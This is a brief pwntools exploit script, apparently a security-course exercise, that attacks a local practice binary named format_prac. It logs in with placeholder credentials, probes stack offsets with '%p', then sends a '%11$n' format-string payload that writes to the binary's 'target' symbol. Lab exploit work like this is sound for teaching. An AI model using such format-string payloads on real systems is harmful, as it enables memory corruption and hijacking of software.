from pwn import *

local = "./format_prac"
p = process(local)

# outputs = []

# for i in range(40):
#     p = process('./format_prac')
#     print(p.recv(4096).decode())
#     p.sendline(f"%{i}$pAAAABBBB".encode('utf-8'))
#     outputs.append(f"{i}: {p.recv(4096).decode()}")
#     p.close()

# for o in outputs:
#     print(o)

p = process('./format_prac')

print(p.recv(4096).decode())


p.sendline('COMP6447_ADMIN')

print(p.recv(4096).decode())

p.sendline('___PASSWORD___')

print(p.recv(4096).decode())

payload = b"a%11$n.." + p64(p.elf.symbols['target'])

# gdb.attach(p)

p.sendline(payload)

print(p.recv(4096).decode())

# p.close()

p.interactive()


